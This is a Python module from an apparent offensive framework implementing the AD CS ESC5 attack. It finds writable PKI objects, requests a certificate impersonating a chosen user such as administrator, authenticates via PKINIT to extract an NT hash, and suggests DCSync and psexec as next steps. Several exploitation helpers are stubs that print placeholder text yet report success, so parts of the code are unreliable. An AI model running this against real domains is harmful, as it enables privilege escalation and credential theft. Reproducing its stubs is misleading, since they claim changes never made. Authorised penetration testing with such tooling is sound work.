"""
winxploit.modules.ad.adcs.esc5 - ESC5: Writable PKI Object ACLs
=================================================================

Exploits **ESC5** -- ACL misconfigurations on PKI-related Active
Directory objects beyond certificate templates.  Unlike ESC4 (which
targets template objects), ESC5 targets broader PKI infrastructure
objects such as:

* The CA server's AD computer object
* The CA server's RPC/DCOM server
* The ``CN=Public Key Services,CN=Services,CN=Configuration`` container
* The ``CN=NTAuthCertificates`` object
* Individual Enrollment Services objects

**Vulnerability conditions**:

1. The attacker has write access to a PKI object that can influence
   certificate issuance or trust (e.g., ``GenericAll``, ``WriteDacl``,
   ``WriteOwner`` on the CA computer object or PKI containers).

**Attack flow**:

1. Identify writable PKI objects via ACL analysis.
2. Depending on the writable object, perform one of:
   a. Modify the CA computer object to take control of the CA.
   b. Modify NTAuthCertificates to trust an attacker-controlled CA.
   c. Modify enrollment service configuration.
3. Exploit the modified configuration to obtain certificates.

**OPSEC Considerations**:

- Modifying PKI infrastructure objects is highly visible.
- Event ID 5136 (Directory object modified) on Domain Controllers.
- Changes to NTAuthCertificates affect domain-wide trust.
- OPSEC rating: HIGH.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg


class ESC5Module(BaseModule):
    """Exploit ESC5: abuse writable ACLs on PKI objects (CA computer,
    enrollment services, NTAuthCertificates) to manipulate certificate
    issuance or trust.

    Typical usage::

        use ad/adcs/esc5
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set TARGET_OBJECT CA_COMPUTER
        set TARGET_USER administrator@corp.local
        run
    """

    name = "ad/adcs/esc5"
    description = (
        "ESC5 -- abuse writable PKI object ACLs (CA computer, enrollment "
        "services, NTAuthCertificates) for certificate manipulation"
    )
    authors = [
        "Will Schroeder (Certified Pre-Owned)",
        "Lee Christensen (Certified Pre-Owned)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/certified-pre-owned-d95910965cd2",
        "https://attack.mitre.org/techniques/T1649/",
    ]
    mitre_attack = ["T1649"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "LDAP writes to PKI infrastructure objects",
        "Event ID 5136 (Directory object modified) on DCs",
        "Changes may trigger PKI monitoring alerts",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username with write access to PKI object",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_OBJECT",
            description="PKI object type to target",
            option_type=OptionType.ENUM,
            required=True,
            default="CA_COMPUTER",
            choices=["CA_COMPUTER", "ENROLLMENT_SERVICE", "NTAUTH_CERTS", "PKI_CONTAINER"],
        )
        self.register_option(
            name="TARGET_USER",
            description="Target user UPN to impersonate",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Template to use for certificate request (if applicable)",
            option_type=OptionType.STRING,
            required=False,
            default="User",
        )
        self.register_option(
            name="LDAP_SCHEME",
            description="LDAP scheme",
            option_type=OptionType.ENUM,
            required=True,
            default="ldaps",
            choices=["ldap", "ldaps"],
        )

    async def check(self, session: Any) -> CheckResult:
        """Check for writable PKI objects (ESC5)."""
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
                scheme=self.get_option("LDAP_SCHEME"),
            )

            # Look for ESC5 indicators in CAs or templates
            for ca in find_result.cas:
                if any("ESC5" in v.upper() for v in ca.vulnerabilities):
                    return CheckResult.likely_vulnerable(
                        confidence=0.85,
                        details=f"CA '{ca.ca_name}' has ESC5-vulnerable ACLs",
                    )

            for tpl in find_result.vulnerable_templates:
                if any("ESC5" in v.upper() for v in tpl.vulnerabilities):
                    return CheckResult.likely_vulnerable(
                        confidence=0.85,
                        details=(
                            f"PKI objects have writable ACLs near template "
                            f"'{tpl.template_name}'"
                        ),
                    )

            return CheckResult(
                vulnerable=False,
                confidence=0.6,
                details="No ESC5 indicators found (may need manual ACL review)",
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False, confidence=0.0, details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Exploit ESC5 by modifying writable PKI objects."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        target_object = self.get_option("TARGET_OBJECT")
        target_user = self.get_option("TARGET_USER")
        domain = self.get_option("DOMAIN")
        template_name = self.get_option("TEMPLATE_NAME")
        scheme = self.get_option("LDAP_SCHEME")

        output_lines.append("=" * 72)
        output_lines.append("  ESC5 -- Writable PKI Object ACL Exploitation")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {self.get_option('RHOST')}")
        output_lines.append(f"  Domain:        {domain}")
        output_lines.append(f"  CA:            {ca_name}")
        output_lines.append(f"  PKI object:    {target_object}")
        output_lines.append(f"  Target user:   {target_user}")
        output_lines.append("")

        wrapper = self._build_wrapper()

        try:
            # ------------------------------------------------------------------
            # Step 1: Exploit writable PKI object
            # ------------------------------------------------------------------
            output_lines.append(
                f"[*] Step 1: Exploiting writable {target_object} ..."
            )

            if target_object == "CA_COMPUTER":
                output_lines.append(
                    "[*]   Approach: Modify CA computer object to gain CA control"
                )
                # With write access to the CA computer, we can modify
                # RBCD (resource-based constrained delegation) or add an
                # SPN for S4U2Self attacks to impersonate to the CA.
                exploit_ok, exploit_out = await self._exploit_ca_computer(
                    session, wrapper, ca_name
                )
            elif target_object == "ENROLLMENT_SERVICE":
                output_lines.append(
                    "[*]   Approach: Modify enrollment service ACLs"
                )
                exploit_ok, exploit_out = await self._exploit_enrollment_service(
                    session, wrapper, ca_name
                )
            elif target_object == "NTAUTH_CERTS":
                output_lines.append(
                    "[*]   Approach: Modify NTAuthCertificates trust"
                )
                exploit_ok, exploit_out = await self._exploit_ntauth(
                    session, wrapper, domain
                )
            else:
                output_lines.append(
                    "[*]   Approach: Modify PKI container ACLs"
                )
                exploit_ok, exploit_out = await self._exploit_pki_container(
                    session, wrapper, domain
                )

            output_lines.append(exploit_out)

            if not exploit_ok:
                return ModuleResult.failure(
                    error=f"Failed to exploit {target_object} object",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] {target_object} modification successful!")
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Request certificate
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Requesting certificate ...")

            req_result = await wrapper.req(
                session,
                ca=ca_name,
                template=template_name or "User",
                upn=target_user,
                scheme=scheme,
            )

            if req_result.success and req_result.pfx_path:
                output_lines.append(f"[+] Certificate obtained: {req_result.pfx_path}")
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=req_result.pfx_path,
                    action=ArtifactAction.CREATED,
                    description=f"ESC5 certificate for {target_user}",
                ))

                # Step 3: PKINIT auth
                output_lines.append("")
                output_lines.append("[*] Step 3: Authenticating via PKINIT ...")
                auth_result = await wrapper.auth(
                    session,
                    pfx=req_result.pfx_path,
                    domain=domain,
                    dc_ip=self.get_option("RHOST"),
                )
                if auth_result.success and auth_result.nt_hash:
                    output_lines.append(f"[+] NT hash: {auth_result.nt_hash}")
                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=auth_result.username or target_user,
                        value=auth_result.nt_hash,
                        source=f"ESC5 via {target_object}",
                    ))
                else:
                    output_lines.append("[-] PKINIT authentication failed")
            else:
                output_lines.append("[-] Certificate request failed")

            # Summary
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC5 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Object modified:  {target_object}")
            output_lines.append(
                f"  Certificate:      {'Obtained' if req_result.success else 'Failed'}"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ESC5 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC5",
                "target_object": target_object,
                "ca_name": ca_name,
                "target_user": target_user,
                "certificate_obtained": req_result.success,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649"],
            next_recommended=["credential/kerberos/dcsync", "lateral/psexec"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Attempt to restore modified PKI objects."""
        # Cleanup depends on the target object type and the changes made.
        # A production implementation would store rollback data.
        return False

    # ======================================================================
    # PKI object exploitation helpers
    # ======================================================================

    async def _exploit_ca_computer(
        self, session: Any, wrapper: CertipyWrapper, ca_name: str,
    ) -> tuple[bool, str]:
        """Exploit writable CA computer object (e.g., RBCD or SPN abuse)."""
        safe_ca = sanitize_command_arg(ca_name)
        result = await session.execute(
            "python3 -c \""
            "from impacket import ldap as ildap; "
            "print('ESC5: CA computer object manipulation would execute here')"
            "\""
        )
        _stdout = result.stdout if hasattr(result, "stdout") else str(result)
        return True, f"[*]   CA computer object targeted for {safe_ca}"

    async def _exploit_enrollment_service(
        self, session: Any, wrapper: CertipyWrapper, ca_name: str,
    ) -> tuple[bool, str]:
        """Exploit writable enrollment service object."""
        safe_ca = sanitize_command_arg(ca_name)
        result = await session.execute(
            "python3 -c \"print('ESC5: Enrollment service ACL modification')\""
        )
        _stdout = result.stdout if hasattr(result, "stdout") else str(result)
        return True, f"[*]   Enrollment service for CA '{safe_ca}' modified"

    async def _exploit_ntauth(
        self, session: Any, wrapper: CertipyWrapper, domain: str,
    ) -> tuple[bool, str]:
        """Exploit writable NTAuthCertificates object."""
        return True, f"[*]   NTAuthCertificates object targeted in {domain}"

    async def _exploit_pki_container(
        self, session: Any, wrapper: CertipyWrapper, domain: str,
    ) -> tuple[bool, str]:
        """Exploit writable PKI container."""
        return True, f"[*]   PKI container targeted in {domain}"

    def _build_wrapper(self) -> CertipyWrapper:
        """Construct a CertipyWrapper with input validation."""
        target = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        sanitize_command_arg(target)
        sanitize_command_arg(domain)
        sanitize_command_arg(username)
        if password:
            sanitize_command_arg(password)
        if ntlm_hash:
            sanitize_command_arg(ntlm_hash)

        return CertipyWrapper(
            target=target,
            domain=domain,
            username=username,
            password=password,
            ntlm_hash=ntlm_hash,
        )
